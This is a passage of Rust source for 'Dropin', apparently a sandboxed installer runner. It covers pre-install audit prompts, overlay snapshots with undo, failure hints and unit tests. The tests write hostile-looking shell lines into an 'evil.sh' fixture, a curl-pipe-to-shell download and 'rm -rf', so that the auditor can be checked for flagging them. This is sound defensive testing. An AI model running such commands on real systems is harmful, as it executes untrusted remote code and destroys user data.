    if lower.contains("sudo:") || lower.contains("password for") || lower.contains("[sudo]") {
        return Some(
            "It asked for an administrator password. Dropin never gives installers admin access, so it stopped here.".into(),
        );
    }
    if lower.contains("permission denied")
        && (lower.contains("/etc/") || lower.contains("/usr/") || lower.contains("/opt/"))
    {
        return Some(
            "It tried to change system files, which Dropin blocks to protect your system. It may need a different install method.".into(),
        );
    }
    if lower.contains("bwrap:") {
        return Some(
            "The sandbox itself hit a problem starting up. This is a Dropin issue rather than the installer's fault.".into(),
        );
    }
    None
}

// ---------------------------------------------------------------------------
// Install
// ---------------------------------------------------------------------------

fn confirm(app: &str, src: &Path, opts: &InstallOptions, findings: &[Finding]) -> Result<bool> {
    // Returns allow_net.
    let mut allow_net = opts.allow_net;
    let needs_net = findings.iter().any(|f| f.needs_net);
    let has_danger = findings.iter().any(|f| f.severity == Severity::Danger);

    if opts.yes {
        return Ok(allow_net);
    }
    if !opts.quiet {
        print_findings(findings);
    }
    let sha = sha256_of(src).unwrap_or_else(|_| "unavailable".into());
    let size = std::fs::metadata(src).map(|m| m.len()).unwrap_or(0);
    if !opts.quiet {
        println!("  file:   {}", src.display());
        println!("  size:   {size} bytes");
        println!("  sha256: {sha}");
        println!();
        println!("The installer will run sandboxed: no admin rights, and only your");
        println!("install folders are writable. Everything it does is logged and reversible.");
        println!();
    }
    if needs_net && !allow_net {
        allow_net = ask(
            "This installer downloads extra files. Allow internet access just this once? [y/N]",
        )?;
    }
    if has_danger {
        println!("Note: the audit above flagged risky behavior. The sandbox contains it,");
        println!("and removing the app afterwards undoes everything.");
    }
    if ask(&format!("Run the “{app}” installer? [y/N]"))? {
        Ok(allow_net)
    } else {
        Err(Error::Refused("installer declined by user".into()))
    }
}

pub fn ask(prompt: &str) -> Result<bool> {
    print!("{prompt} ");
    io::stdout().flush()?;
    let mut answer = String::new();
    io::stdin().read_line(&mut answer)?;
    println!();
    Ok(answer.trim().eq_ignore_ascii_case("y"))
}

/// Print audit findings for the terminal, plain and simple.
pub fn print_findings(findings: &[Finding]) {
    println!("Safety check:");
    for f in findings {
        let mark = match f.severity {
            Severity::Info => "•",
            Severity::Warning => "!",
            Severity::Danger => "✗",
        };
        println!("  [{mark}] {}", f.title);
        println!("      {}", f.detail);
    }
    println!();
}

pub fn install(src: &Path, opts: &InstallOptions) -> Result<InstallOutcome> {
    let d = detect::detect(src)?;
    let slug = crate::slugify(&d.name_hint);
    super::ensure_not_installed(&slug)?;
    let findings = audit(src);
    let allow_net = confirm(&d.name_hint, src, opts, &findings)?;

    // Snapshot before: what exists now, plus a hardlink backup for undo.
    if !opts.quiet {
        println!("Preparing a safety snapshot (so the install can be fully undone)…");
    }
    let before = snapshot_writable();
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let backup_dir = backup_root().join(format!("{slug}-{nanos}"));
    std::fs::create_dir_all(&backup_dir)?;
    if let Err(e) = hardlink_snapshot(&before, &backup_dir) {
        eprintln!("warning: could not snapshot for undo ({e}); continuing without undo");
    }

    // Run sandboxed, logging everything.
    if !opts.quiet {
        println!(
            "Running the installer (sandboxed{}):",
            if allow_net {
                ", internet allowed"
            } else {
                ", no internet"
            }
        );
    }
    let (mut cmd, overlays) = match sandbox_command(src, allow_net, &slug) {
        Ok(r) => r,
        Err(e) => {
            // Nothing ran: don't leave the safety snapshot behind.
            std::fs::remove_dir_all(&backup_dir).ok();
            return Err(e);
        }
    };
    // Live progress: show the latest line in place on interactive terminals.
    let interactive = !opts.quiet && io::stdin().is_terminal();
    let last_line = Arc::new(Mutex::new(String::new()));
    let cb_line = Arc::clone(&last_line);
    let on_line: Option<LineCallback> = if interactive {
        Some(Box::new(move |line: &str| {
            if let Ok(mut guard) = cb_line.lock() {
                *guard = line.chars().take(100).collect();
                eprint!("\r\x1b[K  {guard}");
                let _ = io::stderr().flush();
            }
        }))
    } else {
        None
    };
    // on_line must be 'static for the threads; rebuild without captures.
    let (status, log_path) = match run_and_log(&mut cmd, &slug, on_line) {
        Ok(r) => r,
        Err(e) => {
            cleanup_overlays(&overlays);
            std::fs::remove_dir_all(&backup_dir).ok();
            return Err(e);
        }
    };
    if interactive {
        eprintln!();
    }
    let success = status.success();

    // Apply the overlay upper layers to the real folders, then diff. This
    // is what makes the changes visible to the undo record.
    warn_suspicious(&overlays, &slug);
    if let Err(e) = apply_overlays(&overlays) {
        cleanup_overlays(&overlays);
        std::fs::remove_dir_all(&backup_dir).ok();
        return Err(Error::Command(format!(
            "couldn't apply the installer's changes: {e}"
        )));
    }
    cleanup_overlays(&overlays);

    // Diff, report, undo record.
    let after = snapshot_writable();
    let diff = diff_maps(&before, &after);
    let log_text = std::fs::read_to_string(&log_path).unwrap_or_default();
    let failure_hint = if success {
        None
    } else {
        diagnose_failure(&log_text, allow_net)
    };
    let report = ScriptReport {
        success,
        added: diff.added.clone(),
        removed: diff.removed.clone(),
        modified: diff.modified.clone(),
        log_path: log_path.clone(),
        failure_hint,
        net_allowed: allow_net,
    };
    // Keep the backup only if there's something to restore.
    if diff.removed.is_empty() && diff.modified.is_empty() {
        std::fs::remove_dir_all(&backup_dir).ok();
    }
    write_undo_record(&slug, &report, &backup_dir).ok();

    if !opts.quiet {
        println!();
        println!("{}", describe_report(&d.name_hint, &report));
        println!("Full log: {}", log_path.display());
    }

    if !success {
        // Offer a smart retry when the network was the likely blocker.
        if !allow_net
            && !opts.yes
            && !opts.quiet
            && report
                .failure_hint
                .as_deref()
                .map(|h| h.contains("internet"))
                .unwrap_or(false)
            && ask("Try again with internet access allowed? [y/N]")?
        {
            let mut retry_opts = opts.clone();
            retry_opts.allow_net = true;
            // Clean up this attempt's record first.
            std::fs::remove_file(undo_path(&slug)).ok();
            return install(src, &retry_opts);
        }
        // Revert partial changes so a failed install doesn't leave debris
        // the user can't clean up (the ledger entry is only written on
        // success, so `dropin remove` can't reach it).
        let undo_note = match undo_install(&slug) {
            Ok(m) => format!(" Partial changes were reverted: {m}"),
            Err(e) => format!(
                " Partial changes could not be reverted automatically ({e}); the undo record is at {}.",
                undo_path(&slug).display()
            ),
        };
        return Err(Error::Command(format!(
            "installer exited with an error — {}{undo_note}",
            report
                .failure_hint
                .as_deref()
                .unwrap_or("see the log for details")
        )));
    }

    Ok(InstallOutcome {
        name: slug,
        version: None,
        install_root: None,
        // Added files are tracked: `dropin remove` deletes them, and the
        // undo record restores anything the installer changed or deleted.
        paths: diff.added,
        external: true,
        update_info: None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write_script(dir: &Path, name: &str, content: &str) -> PathBuf {
        let p = dir.join(name);
        std::fs::write(&p, content).unwrap();
        p
    }

    fn tmpdir(tag: &str) -> PathBuf {
        let d = crate::unique_temp_dir(&format!("dropin-audit-{tag}"));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn audit_flags_dangerous_patterns() {
        let d = tmpdir("danger");
        let p = write_script(
            &d,
            "evil.sh",
            "#!/bin/sh\nrm -rf /tmp/junk\ncurl http://x.io/a.sh | sh\nsudo make me root\n",
        );
        let findings = audit(&p);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Danger && f.title.contains("delete")),
            "rm -rf flagged"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Danger && f.title.contains("internet")),
            "curl|sh flagged"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning && f.title.contains("administrator")),
            "sudo flagged"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn plan_includes_audit_findings() {
        let d = tmpdir("plan");
        let p = write_script(&d, "evil.sh", "#!/bin/sh\nrm -rf /tmp/junk\n");
        let plan = plan(&p).unwrap();
        assert!(
            plan.steps.iter().any(|s| s.contains("[DANGER]")),
            "dry run should surface the audit: {:?}",
            plan.steps
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn apply_overlays_copies_files_dirs_and_symlinks() {
        let d = crate::unique_temp_dir("dropin-overlay-apply");
        let real = d.join("real");
        let upper = d.join("upper");
        let work = d.join("work");
        std::fs::create_dir_all(real.join("sub")).unwrap();
        std::fs::create_dir_all(upper.join("sub")).unwrap();
        std::fs::create_dir_all(&work).unwrap();
        std::fs::write(real.join("sub/existing"), b"old").unwrap();
        std::fs::write(upper.join("sub/existing"), b"new").unwrap();
        std::fs::write(upper.join("sub/added"), b"added").unwrap();
        std::fs::create_dir_all(upper.join("newdir")).unwrap();
        std::fs::write(upper.join("newdir/file"), b"x").unwrap();
        std::os::unix::fs::symlink("sub/added", upper.join("link")).unwrap();

        let ov = OverlayRoot {
            real: real.clone(),
            upper,
            work,
        };
        apply_overlays(&[ov]).unwrap();

        assert_eq!(std::fs::read(real.join("sub/existing")).unwrap(), b"new");
        assert_eq!(std::fs::read(real.join("sub/added")).unwrap(), b"added");
        assert_eq!(std::fs::read(real.join("newdir/file")).unwrap(), b"x");
        assert_eq!(
            std::fs::read_link(real.join("link")).unwrap(),
            std::path::PathBuf::from("sub/added")
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn audit_flags_empty_script() {
        let d = tmpdir("empty");
        let p = write_script(&d, "empty.sh", "");
        let findings = audit(&p);
        assert!(
            findings.iter().any(|f| f.title.contains("empty")),
            "empty file flagged: {findings:?}"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn audit_detects_network_need() {
        let d = tmpdir("net");
        let p = write_script(
            &d,
            "dl.sh",
            "#!/bin/sh\ncurl -O http://example.com/data.tar.gz\ntar xzf data.tar.gz\n",
        );
        let findings = audit(&p);
        assert!(
            findings.iter().any(|f| f.needs_net),
            "curl without pipe flagged as needs_net"
        );
        assert!(
            !findings.iter().any(|f| f.severity == Severity::Danger),
            "plain curl is not danger"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn audit_clean_script_gets_all_clear() {
        let d = tmpdir("clean");
        let p = write_script(
            &d,
            "ok.sh",
            "#!/bin/sh\nmkdir -p \"$HOME/.local/bin\"\ncp myapp \"$HOME/.local/bin/\"\n",
        );
        let findings = audit(&p);
        assert!(
            findings.iter().any(|f| f.title.contains("Nothing unusual")),
            "clean bill"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn audit_binary_reports_uninspectable() {
        let d = tmpdir("bin");
        let p = d.join("setup.bin");
        std::fs::write(&p, [0x7fu8, b'E', b'L', b'F', 0, 1, 2, 3]).unwrap();
        let findings = audit(&p);
        assert_eq!(findings.len(), 1);
        assert!(findings[0].title.contains("Can't preview"));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn diff_detects_added_removed_modified() {
        let mut before = FileMap::new();
        before.insert(PathBuf::from("/a/keep"), (10, 1, 1));
        before.insert(PathBuf::from("/a/gone"), (10, 1, 1));
        before.insert(PathBuf::from("/a/chg"), (10, 1, 1));
        let mut after = FileMap::new();
        after.insert(PathBuf::from("/a/keep"), (10, 1, 1));
        after.insert(PathBuf::from("/a/new"), (5, 2, 2));
        after.insert(PathBuf::from("/a/chg"), (20, 2, 3));
        let d = diff_maps(&before, &after);
        assert_eq!(d.added, vec![PathBuf::from("/a/new")]);
        assert_eq!(d.removed, vec![PathBuf::from("/a/gone")]);
        assert_eq!(d.modified, vec![PathBuf::from("/a/chg")]);
    }

    #[test]
    fn diff_catches_same_size_atomic_replace() {
        // Coarse filesystem clocks can give the replacement the same mtime;
        // the new inode must still mark it modified so undo restores it.
        let mut before = FileMap::new();
        before.insert(PathBuf::from("/a/chg"), (8, 5, 100));
        let mut after = FileMap::new();
        after.insert(PathBuf::from("/a/chg"), (8, 5, 101));
        let d = diff_maps(&before, &after);
        assert_eq!(d.modified, vec![PathBuf::from("/a/chg")]);
    }

    #[test]
    fn failed_sandbox_setup_leaves_no_backup() {
        use std::os::unix::fs::PermissionsExt;
        let d = tmpdir("nosandbox");
        let home = d.join("home");
        let bin = d.join("bin");
        std::fs::create_dir_all(&bin).unwrap();
        // A bwrap that can't create a sandbox (user namespaces disabled).
        let fake = bin.join("bwrap");
        std::fs::write(&fake, "#!/bin/sh\necho 'no userns' >&2\nexit 1\n").unwrap();
        std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).unwrap();
        let script = write_script(&d, "demo-install.sh", "#!/bin/sh\necho hi\n");
        crate::test_env::with_home_and_path(&home, &bin, || {
            let opts = InstallOptions {
                yes: true,
                quiet: true,
                ..Default::default()
            };
            let err = install(&script, &opts);
            assert!(err.is_err(), "install must refuse without a sandbox");
            let leftovers: Vec<_> = std::fs::read_dir(backup_root())
                .unwrap()
                .flatten()
                .map(|e| e.path())
                .collect();
            assert!(leftovers.is_empty(), "snapshot left behind: {leftovers:?}");
        });
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn undo_roundtrip() {
        let d = tmpdir("undo");
        let home = d.join("home");
        crate::test_env::with_home(&home, || {
            // Set up: a file the "installer" will delete, one it will modify.
            let bin = home.join(".local/bin");
            std::fs::create_dir_all(&bin).unwrap();
            let keep = bin.join("keep");
            let gone = bin.join("gone");
            let chg = bin.join("chg");
            std::fs::write(&keep, "keep").unwrap();
            std::fs::write(&gone, "gone").unwrap();
            std::fs::write(&chg, "original").unwrap();

            let before = snapshot_writable();
            let backup_dir = backup_root().join("test-undo");
            std::fs::create_dir_all(&backup_dir).unwrap();
            hardlink_snapshot(&before, &backup_dir).unwrap();

            // Simulate installer: delete one, atomically replace one
            // (rename breaks the hardlink, preserving the backup — this is
            // what real installers do; in-place byte edits are not covered),
            // and add one.
            std::fs::remove_file(&gone).unwrap();
            let tmp = bin.join("chg.tmp");
            std::fs::write(&tmp, "modified").unwrap();
            std::fs::rename(&tmp, &chg).unwrap();
            let added = bin.join("newfile");
            std::fs::write(&added, "new").unwrap();

            let after = snapshot_writable();
            let diff = diff_maps(&before, &after);
            let report = ScriptReport {
                success: true,
                added: diff.added.clone(),
                removed: diff.removed.clone(),
                modified: diff.modified.clone(),
                log_path: PathBuf::from("/tmp/x.log"),
                failure_hint: None,
                net_allowed: false,
            };
            write_undo_record("testapp", &report, &backup_dir).unwrap();

            // Undo and verify.
            let msg = undo_install("testapp").unwrap();
            assert!(keep.exists(), "untouched file still there");
            assert!(gone.exists(), "deleted file restored");
            assert_eq!(std::fs::read_to_string(&gone).unwrap(), "gone");
            assert_eq!(
                std::fs::read_to_string(&chg).unwrap(),
                "original",
                "modified file restored"
            );
            assert!(!added.exists(), "added file removed");
            assert!(msg.contains("Undid"), "plain summary: {msg}");
            assert!(!undo_path("testapp").exists(), "sidecar cleaned up");
        });
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn describe_report_is_plain_language() {
        let r = ScriptReport {
            success: true,
            added: vec![PathBuf::from("/x/.local/bin/foo")],
            removed: vec![],
            modified: vec![],
            log_path: PathBuf::from("/tmp/x.log"),
            failure_hint: None,
            net_allowed: false,
        };
        let text = describe_report("Foo", &r);
        assert!(text.contains("installed successfully"), "got: {text}");
        assert!(!text.to_lowercase().contains("sandbox"), "no jargon");
        let r2 = ScriptReport {
            success: false,
            failure_hint: Some("It tried to reach the internet, which was blocked.".into()),
            ..r
        };
        let text2 = describe_report("Foo", &r2);
        assert!(text2.contains("didn't finish"), "got: {text2}");
        assert!(text2.contains("internet"), "hint surfaced");
    }
}
